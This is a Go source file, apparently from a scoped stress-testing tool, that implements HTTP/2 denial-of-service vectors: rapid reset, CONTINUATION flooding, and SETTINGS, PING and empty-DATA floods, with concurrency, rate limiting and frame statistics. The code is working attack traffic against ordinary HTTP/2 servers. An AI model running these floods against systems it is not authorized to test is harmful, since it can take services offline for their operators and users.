package stress

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"
)

const (
	h2MaxHeaderBlockBytes       = 64 << 10
	h2MaxFrameBytes             = 16 << 10
	h2DefaultContinuationFrames = 16
	h2DefaultFrameBytes         = 1024
	h2ContinuationFirstFragment = 64
)

var errH2ConnBroken = errors.New("stress: http2 connection broken")

const (
	h2KeyData = iota
	h2KeyHeaders
	h2KeyPriority
	h2KeyRSTStream
	h2KeySettings
	h2KeySettingsAck
	h2KeyPushPromise
	h2KeyPing
	h2KeyPingAck
	h2KeyGoAway
	h2KeyWindowUpdate
	h2KeyContinuation
	h2KeyOther
	h2KeyCount
)

var h2KeyNames = [h2KeyCount]string{
	"DATA", "HEADERS", "PRIORITY", "RST_STREAM", "SETTINGS", "SETTINGS_ACK",
	"PUSH_PROMISE", "PING", "PING_ACK", "GOAWAY", "WINDOW_UPDATE", "CONTINUATION", "OTHER",
}

type h2FrameCounters struct {
	sent [h2KeyCount]atomic.Int64
	recv [h2KeyCount]atomic.Int64
}

func (c *h2FrameCounters) maps() (map[string]int64, map[string]int64) {
	sent := make(map[string]int64)
	recv := make(map[string]int64)
	for i, name := range h2KeyNames {
		if n := c.sent[i].Load(); n > 0 {
			sent[name] = n
		}
		if n := c.recv[i].Load(); n > 0 {
			recv[name] = n
		}
	}
	if len(sent) == 0 {
		sent = nil
	}
	if len(recv) == 0 {
		recv = nil
	}
	return sent, recv
}

func h2FrameKey(f http2.Frame) int {
	h := f.Header()
	switch h.Type {
	case http2.FrameData:
		return h2KeyData
	case http2.FrameHeaders:
		return h2KeyHeaders
	case http2.FramePriority:
		return h2KeyPriority
	case http2.FrameRSTStream:
		return h2KeyRSTStream
	case http2.FrameSettings:
		if h.Flags.Has(http2.FlagSettingsAck) {
			return h2KeySettingsAck
		}
		return h2KeySettings
	case http2.FramePushPromise:
		return h2KeyPushPromise
	case http2.FramePing:
		if h.Flags.Has(http2.FlagPingAck) {
			return h2KeyPingAck
		}
		return h2KeyPing
	case http2.FrameGoAway:
		return h2KeyGoAway
	case http2.FrameWindowUpdate:
		return h2KeyWindowUpdate
	case http2.FrameContinuation:
		return h2KeyContinuation
	default:
		return h2KeyOther
	}
}

type h2RunStats struct {
	attempts, sent, bytes, errors, timeouts atomic.Int64
	connectionsOpened, active, peakActive   atomic.Int64
	streamsOpened, streamsReset             atomic.Int64
	frames                                  h2FrameCounters
}

func (s *h2RunStats) noteError(ctx context.Context, err error) {
	if err == nil || errors.Is(err, errH2ConnBroken) || localStop(ctx, err) {
		return
	}
	s.errors.Add(1)
	if isTimeoutError(err) {
		s.timeouts.Add(1)
	}
}

type h2Wire struct {
	conn       net.Conn
	ctx        context.Context
	timeout    time.Duration
	writeMu    sync.Mutex
	writeFr    *http2.Framer
	readFr     *http2.Framer
	readerDone chan struct{}
	closeOnce  sync.Once
	stopAfter  func() bool
	stats      *h2RunStats
	broken     atomic.Bool
	stopping   atomic.Bool
}

func (w *h2Wire) shutConn() {
	w.closeOnce.Do(func() {
		_ = w.conn.Close()
	})
}

func (w *h2Wire) close() {
	w.stopping.Store(true)
	w.shutConn()
	if w.stopAfter != nil {
		w.stopAfter()
	}
	<-w.readerDone
}

func (w *h2Wire) doWrite(fn func(*http2.Framer) error) error {
	w.writeMu.Lock()
	defer w.writeMu.Unlock()
	if w.broken.Load() {
		return errH2ConnBroken
	}
	_ = w.conn.SetWriteDeadline(writeDeadline(w.ctx, w.timeout))
	return fn(w.writeFr)
}

func (w *h2Wire) writeHeaders(streamID uint32, block []byte, endStream, endHeaders bool) error {
	return w.doWrite(func(fr *http2.Framer) error {
		return fr.WriteHeaders(http2.HeadersFrameParam{
			StreamID: streamID, BlockFragment: block, EndStream: endStream, EndHeaders: endHeaders,
		})
	})
}

func (w *h2Wire) writeData(streamID uint32, data []byte) error {
	return w.doWrite(func(fr *http2.Framer) error {
		return fr.WriteData(streamID, false, data)
	})
}

func (w *h2Wire) writeSettings() error {
	return w.doWrite(func(fr *http2.Framer) error {
		return fr.WriteSettings()
	})
}

func (w *h2Wire) writePing(data [8]byte) error {
	return w.doWrite(func(fr *http2.Framer) error {
		return fr.WritePing(false, data)
	})
}

func (w *h2Wire) writeRSTStream(streamID uint32, code http2.ErrCode) error {
	return w.doWrite(func(fr *http2.Framer) error {
		return fr.WriteRSTStream(streamID, code)
	})
}

// readLoop is the only reader of the connection. It tracks received frames and
// answers peer SETTINGS/PING as required by RFC 9113. GOAWAY or EOF marks the
// connection unusable so the worker reconnects within its shared budgets.
func (w *h2Wire) readLoop() {
	defer close(w.readerDone)
	for {
		frame, err := w.readFr.ReadFrame()
		if err != nil {
			if !w.stopping.Load() && !w.broken.Load() {
				w.stats.noteError(w.ctx, err)
			}
			w.broken.Store(true)
			w.shutConn()
			return
		}
		w.stats.frames.recv[h2FrameKey(frame)].Add(1)
		switch f := frame.(type) {
		case *http2.SettingsFrame:
			if f.IsAck() {
				continue
			}
			if err := w.doWrite(func(fr *http2.Framer) error { return fr.WriteSettingsAck() }); err != nil {
				w.broken.Store(true)
				w.shutConn()
				return
			}
			w.stats.frames.sent[h2KeySettingsAck].Add(1)
		case *http2.PingFrame:
			if f.IsAck() {
				continue
			}
			data := f.Data
			if err := w.doWrite(func(fr *http2.Framer) error { return fr.WritePing(true, data) }); err != nil {
				w.broken.Store(true)
				w.shutConn()
				return
			}
			w.stats.frames.sent[h2KeyPingAck].Add(1)
		case *http2.GoAwayFrame:
			w.broken.Store(true)
			w.shutConn()
			return
		}
	}
}

func dialH2Wire(ctx context.Context, cfg VectorConfig, target h2Target, mode string, tlsBase *tls.Config, stats *h2RunStats) (*h2Wire, error) {
	dialer := &net.Dialer{Timeout: cfg.Timeout}
	raw, err := dialer.DialContext(ctx, "tcp", target.addr)
	if err != nil {
		return nil, err
	}
	conn := net.Conn(raw)
	if mode == "tls-alpn" {
		tcfg := tlsBase.Clone()
		if tcfg.ServerName == "" {
			tcfg.ServerName = target.serverName
		}
		tconn := tls.Client(raw, tcfg)
		hctx, hcancel := context.WithTimeout(ctx, cfg.Timeout)
		_ = raw.SetDeadline(writeDeadline(ctx, cfg.Timeout))
		herr := tconn.HandshakeContext(hctx)
		hcancel()
		if herr != nil {
			_ = raw.Close()
			return nil, herr
		}
		if got := tconn.ConnectionState().NegotiatedProtocol; got != "h2" {
			_ = raw.Close()
			return nil, fmt.Errorf("stress: http2 TLS ALPN negotiated %q, want \"h2\"", got)
		}
		_ = tconn.SetDeadline(time.Time{})
		conn = tconn
	}
	w := &h2Wire{
		conn: conn, ctx: ctx, timeout: cfg.Timeout,
		writeFr: http2.NewFramer(conn, nil), readFr: http2.NewFramer(nil, conn),
		readerDone: make(chan struct{}), stats: stats,
	}
	w.readFr.SetMaxReadFrameSize(h2MaxFrameBytes)
	w.stopAfter = context.AfterFunc(ctx, func() {
		_ = conn.SetDeadline(time.Now())
	})

	w.writeMu.Lock()
	_ = conn.SetWriteDeadline(writeDeadline(ctx, cfg.Timeout))
	_, werr := io.WriteString(conn, http2.ClientPreface)
	w.writeMu.Unlock()
	if werr != nil {
		w.stopAfter()
		w.shutConn()
		return nil, werr
	}
	if err := w.writeSettings(); err != nil {
		w.stopAfter()
		w.shutConn()
		return nil, err
	}
	stats.frames.sent[h2KeySettings].Add(1)
	go w.readLoop()
	return w, nil
}

func isH2FrameVector(vector string) bool {
	switch vector {
	case "h2-rapid-reset", "h2-continuation", "h2-settings", "h2-ping", "h2-empty-data":
		return true
	default:
		return false
	}
}

func h2ContinuationValues(vector string, cfg VectorConfig) (int, int, error) {
	if vector != "h2-continuation" {
		if cfg.H2ContinuationFrames != 0 || cfg.H2FrameBytes != 0 {
			return 0, 0, errors.New("stress: h2_continuation_frames/h2_frame_bytes are only valid for h2-continuation")
		}
		return 0, 0, nil
	}
	n := cfg.H2ContinuationFrames
	if n == 0 {
		n = h2DefaultContinuationFrames
	}
	if n < 1 || n > 128 {
		return 0, 0, fmt.Errorf("stress: h2_continuation_frames %d outside 1..128", cfg.H2ContinuationFrames)
	}
	b := cfg.H2FrameBytes
	if b == 0 {
		b = h2DefaultFrameBytes
	}
	if b < 1 || b > h2MaxFrameBytes {
		return 0, 0, fmt.Errorf("stress: h2_frame_bytes %d outside 1..%d", cfg.H2FrameBytes, h2MaxFrameBytes)
	}
	if n*b > h2MaxHeaderBlockBytes-h2ContinuationFirstFragment {
		return 0, 0, fmt.Errorf("stress: continuation header block would exceed %d bytes", h2MaxHeaderBlockBytes)
	}
	return n, b, nil
}

func appendH2PlainString(dst []byte, s string) []byte {
	n := len(s)
	if n < 127 {
		dst = append(dst, byte(n))
	} else {
		dst = append(dst, 127)
		n -= 127
		for n >= 128 {
			dst = append(dst, byte(n&0x7f)|0x80)
			n >>= 7
		}
		dst = append(dst, byte(n))
	}
	return append(dst, s...)
}

func hpackIntLen(n int) int {
	if n < 127 {
		return 1
	}
	count := 2
	n -= 127
	for n >= 128 {
		count++
		n >>= 7
	}
	return count
}

// appendH2PaddingHeader appends one valid non-Huffman, never-indexed literal
// header (x-pad) so the encoded block reaches need bytes. It is used only to
// give the CONTINUATION vector a valid header block large enough to split.
func appendH2PaddingHeader(block []byte, need int) ([]byte, error) {
	if len(block) >= need {
		return block, nil
	}
	if need > h2MaxHeaderBlockBytes {
		return nil, fmt.Errorf("stress: header block target %d exceeds %d", need, h2MaxHeaderBlockBytes)
	}
	name := "x-pad"
	nameEncoded := appendH2PlainString(nil, name)
	targetValueBytes := need - len(block) - 1 - len(nameEncoded)
	valLen := targetValueBytes - 1
	for i := 0; i < 8; i++ {
		next := targetValueBytes - hpackIntLen(valLen)
		if next == valLen {
			break
		}
		valLen = next
	}
	if valLen < 0 {
		return nil, errors.New("stress: invalid HPACK padding length")
	}
	out := make([]byte, 0, need)
	out = append(out, block...)
	out = append(out, 0x00) // literal header field without indexing, new name
	out = append(out, nameEncoded...)
	value := make([]byte, valLen)
	for i := range value {
		value[i] = byte('a' + (i % 26))
	}
	out = appendH2PlainString(out, string(value))
	if len(out) != need {
		return nil, fmt.Errorf("stress: HPACK padding produced %d bytes, want %d", len(out), need)
	}
	if len(out) > h2MaxHeaderBlockBytes {
		return nil, fmt.Errorf("stress: header block %d exceeds %d", len(out), h2MaxHeaderBlockBytes)
	}
	return out, nil
}

func encodeH2RequestHeaders(u *url.URL, padTo int) ([]byte, error) {
	path := u.RequestURI()
	if path == "" {
		path = "/"
	}
	var buf bytes.Buffer
	enc := hpack.NewEncoder(&buf)
	fields := []hpack.HeaderField{
		{Name: ":method", Value: "GET", Sensitive: true},
		{Name: ":scheme", Value: strings.ToLower(u.Scheme), Sensitive: true},
		{Name: ":authority", Value: u.Host, Sensitive: true},
		{Name: ":path", Value: path, Sensitive: true},
		{Name: "user-agent", Value: "atomic-lab/1", Sensitive: true},
	}
	for _, f := range fields {
		if err := enc.WriteField(f); err != nil {
			return nil, err
		}
	}
	block := buf.Bytes()
	if len(block) > h2MaxHeaderBlockBytes {
		return nil, fmt.Errorf("stress: encoded header block exceeds %d bytes", h2MaxHeaderBlockBytes)
	}
	if padTo > len(block) {
		var err error
		block, err = appendH2PaddingHeader(block, padTo)
		if err != nil {
			return nil, err
		}
	}
	return block, nil
}

func nextH2Unit(ctx context.Context, limiter *rateLimiter, stats *h2RunStats, maxRequests int64) bool {
	if ctx.Err() != nil {
		return false
	}
	if !limiter.wait(ctx) {
		return false
	}
	return reserve(&stats.attempts, maxRequests)
}

func runH2ModeLoop(ctx context.Context, cfg VectorConfig, vector string, wire *h2Wire, target *h2Target, nFrames, frameBytes int, limiter *rateLimiter, stats *h2RunStats) error {
	switch vector {
	case "h2-rapid-reset":
		streamID := uint32(1)
		for {
			if ctx.Err() != nil || wire.broken.Load() {
				return nil
			}
			if !nextH2Unit(ctx, limiter, stats, cfg.MaxRequests) {
				return nil
			}
			if err := wire.writeHeaders(streamID, target.headerBlock, true, true); err != nil {
				return err
			}
			stats.frames.sent[h2KeyHeaders].Add(1)
			stats.streamsOpened.Add(1)
			stats.bytes.Add(int64(9 + len(target.headerBlock)))
			if err := wire.writeRSTStream(streamID, http2.ErrCodeCancel); err != nil {
				return err
			}
			stats.frames.sent[h2KeyRSTStream].Add(1)
			stats.streamsReset.Add(1)
			stats.bytes.Add(13)
			stats.sent.Add(1)
			if streamID > (1<<31)-3 {
				return nil
			}
			streamID += 2
		}
	case "h2-continuation":
		first := h2ContinuationFirstFragment
		// A header block without END_HEADERS requires every following frame to
		// be CONTINUATION on the same stream. Hold writeMu for the whole
		// sequence so the reader goroutine cannot interleave an automatic
		// SETTINGS/PING ACK between HEADERS and CONTINUATION.
		wire.writeMu.Lock()
		defer wire.writeMu.Unlock()
		if wire.broken.Load() {
			return nil
		}
		_ = wire.conn.SetWriteDeadline(writeDeadline(ctx, wire.timeout))
		if err := wire.writeFr.WriteHeaders(http2.HeadersFrameParam{
			StreamID: 1, BlockFragment: target.headerBlock[:first], EndStream: false, EndHeaders: false,
		}); err != nil {
			return err
		}
		stats.frames.sent[h2KeyHeaders].Add(1)
		stats.streamsOpened.Add(1)
		for i := 0; i < nFrames; i++ {
			if ctx.Err() != nil || wire.broken.Load() {
				return nil
			}
			if !nextH2Unit(ctx, limiter, stats, cfg.MaxRequests) {
				return nil
			}
			if ctx.Err() != nil || wire.broken.Load() {
				return nil
			}
			start := first + i*frameBytes
			fragment := target.headerBlock[start : start+frameBytes]
			_ = wire.conn.SetWriteDeadline(writeDeadline(ctx, wire.timeout))
			if err := wire.writeFr.WriteContinuation(1, false, fragment); err != nil {
				return err
			}
			stats.frames.sent[h2KeyContinuation].Add(1)
			stats.bytes.Add(int64(9 + len(fragment)))
			stats.sent.Add(1)
		}
		return nil
	case "h2-settings":
		for {
			if ctx.Err() != nil || wire.broken.Load() {
				return nil
			}
			if !nextH2Unit(ctx, limiter, stats, cfg.MaxRequests) {
				return nil
			}
			if err := wire.writeSettings(); err != nil {
				return err
			}
			stats.frames.sent[h2KeySettings].Add(1)
			stats.bytes.Add(9)
			stats.sent.Add(1)
		}
	case "h2-ping":
		seed := rand.Uint64()
		var seq uint64
		for {
			if ctx.Err() != nil || wire.broken.Load() {
				return nil
			}
			if !nextH2Unit(ctx, limiter, stats, cfg.MaxRequests) {
				return nil
			}
			seq++
			var data [8]byte
			binary.BigEndian.PutUint64(data[:], seed+seq*0x9e3779b97f4a7c15)
			if err := wire.writePing(data); err != nil {
				return err
			}
			stats.frames.sent[h2KeyPing].Add(1)
			stats.bytes.Add(17)
			stats.sent.Add(1)
		}
	case "h2-empty-data":
		if err := wire.writeHeaders(1, target.headerBlock, false, true); err != nil {
			return err
		}
		stats.frames.sent[h2KeyHeaders].Add(1)
		stats.streamsOpened.Add(1)
		for {
			if ctx.Err() != nil || wire.broken.Load() {
				return nil
			}
			if !nextH2Unit(ctx, limiter, stats, cfg.MaxRequests) {
				return nil
			}
			if err := wire.writeData(1, nil); err != nil {
				return err
			}
			stats.frames.sent[h2KeyData].Add(1)
			stats.bytes.Add(9)
			stats.sent.Add(1)
		}
	default:
		return fmt.Errorf("%w: %s", ErrUnsupportedVector, vector)
	}
}

func runH2Frames(ctx context.Context, cfg VectorConfig, vector string) (VectorStats, error) {
	if cfg.Scope == nil {
		return VectorStats{}, ErrScopeRequired
	}
	mode, err := resolveH2Mode(cfg.H2Mode, cfg.URLs)
	if err != nil {
		return VectorStats{}, err
	}
	parsed, err := parseScopedH2URLs(cfg.URLs, cfg.Scope, mode)
	if err != nil {
		return VectorStats{}, err
	}
	tlsCfg, err := buildH2TLSConfig(cfg, mode)
	if err != nil {
		return VectorStats{}, err
	}
	nFrames, frameBytes, err := h2ContinuationValues(vector, cfg)
	if err != nil {
		return VectorStats{}, err
	}
	targets := make([]h2Target, 0, len(parsed))
	for _, u := range parsed {
		t, err := h2TargetFromURL(u, cfg)
		if err != nil {
			return VectorStats{}, err
		}
		padTo := 0
		if vector == "h2-continuation" {
			padTo = h2ContinuationFirstFragment + nFrames*frameBytes
		}
		block, err := encodeH2RequestHeaders(u, padTo)
		if err != nil {
			return VectorStats{}, err
		}
		t.headerBlock = block
		targets = append(targets, t)
	}

	limiter := newRateLimiter(cfg.RateLimit)
	runCtx, cancel := context.WithTimeout(ctx, cfg.Duration)
	defer cancel()
	start := time.Now()
	var stats h2RunStats
	var next atomic.Uint64
	var wg sync.WaitGroup
	for w := 0; w < cfg.Concurrency; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				if runCtx.Err() != nil || stats.attempts.Load() >= cfg.MaxRequests {
					return
				}
				if !limiter.wait(runCtx) {
					return
				}
				if stats.attempts.Load() >= cfg.MaxRequests {
					return
				}
				target := &targets[int(next.Add(1)-1)%len(targets)]
				wire, err := dialH2Wire(runCtx, cfg, *target, mode, tlsCfg, &stats)
				if err != nil {
					stats.noteError(runCtx, err)
					continue
				}
				stats.connectionsOpened.Add(1)
				cur := stats.active.Add(1)
				observePeak(&stats.peakActive, cur)
				modeErr := runH2ModeLoop(runCtx, cfg, vector, wire, target, nFrames, frameBytes, limiter, &stats)
				if modeErr != nil {
					stats.noteError(runCtx, modeErr)
				}
				wire.close()
				stats.active.Add(-1)
				if localStop(runCtx, nil) || stats.attempts.Load() >= cfg.MaxRequests {
					return
				}
			}
		}()
	}
	wg.Wait()
	sentFrames, recvFrames := stats.frames.maps()
	return VectorStats{
		Vector:            vector,
		Attempts:          stats.attempts.Load(),
		Sent:              stats.sent.Load(),
		Bytes:             stats.bytes.Load(),
		Errors:            stats.errors.Load(),
		DurationMs:        time.Since(start).Milliseconds(),
		ConnectionsOpened: stats.connectionsOpened.Load(),
		PeakActive:        stats.peakActive.Load(),
		Timeouts:          stats.timeouts.Load(),
		FramesSent:        sentFrames,
		FramesRecv:        recvFrames,
		StreamsOpened:     stats.streamsOpened.Load(),
		StreamsReset:      stats.streamsReset.Load(),
	}, nil
}
